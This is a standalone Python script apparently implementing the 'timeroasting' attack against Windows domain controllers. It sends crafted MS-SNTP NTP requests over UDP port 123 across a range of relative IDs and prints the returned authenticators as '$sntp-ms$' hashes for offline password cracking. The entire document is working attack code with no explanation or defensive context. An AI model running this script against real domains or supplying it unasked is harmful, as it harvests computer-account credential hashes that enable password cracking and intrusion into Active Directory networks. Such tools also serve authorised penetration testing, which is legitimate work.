#!/usr/bin/env python3
from binascii import hexlify, unhexlify
from time import time
from socket import socket, AF_INET, SOCK_DGRAM
from select import select
from struct import pack, unpack
import sys

NTP_PREFIX = bytes.fromhex('db0011e9000000000001000000000000e1b8407debc7e50600000000000000000000000000000000e1b8428bffbfcd0a')
DEFAULT_RATE, DEFAULT_GIVEUP_TIME = 180, 24
def fmt(rid,h,s): return f'{rid}:$sntp-ms${hexlify(h).decode()}${hexlify(s).decode()}'

def ntp_roast(dc):
    rate, tout, old, port = DEFAULT_RATE, DEFAULT_GIVEUP_TIME, False, 0
    keyflag = 2**31 if old else 0
    with socket(AF_INET, SOCK_DGRAM) as sock:
        sock.bind(('0.0.0.0', port))
        qi, last, rec, it = 1/rate, time(), set(), iter(range(1,2**31))
        while time() < last + tout:
            rid = next(it, None)
            if rid is not None:
                sock.sendto(NTP_PREFIX + pack('<I', rid ^ keyflag) + b'\x00'*16, (dc, 123))
            ready, _, _ = select([sock], [], [], qi)
            if ready:
                r = sock.recvfrom(120)[0]
                if len(r) == 68:
                    salt, arid, h = r[:48], unpack('<I', r[-20:-16])[0] ^ keyflag, r[-16:]
                    if arid not in rec:
                        rec.add(arid); yield (arid,h,salt)
                    last = time()

if __name__ == '__main__':
    for rid,h,s in ntp_roast(sys.argv[1]):
        print(fmt(rid,h,s))
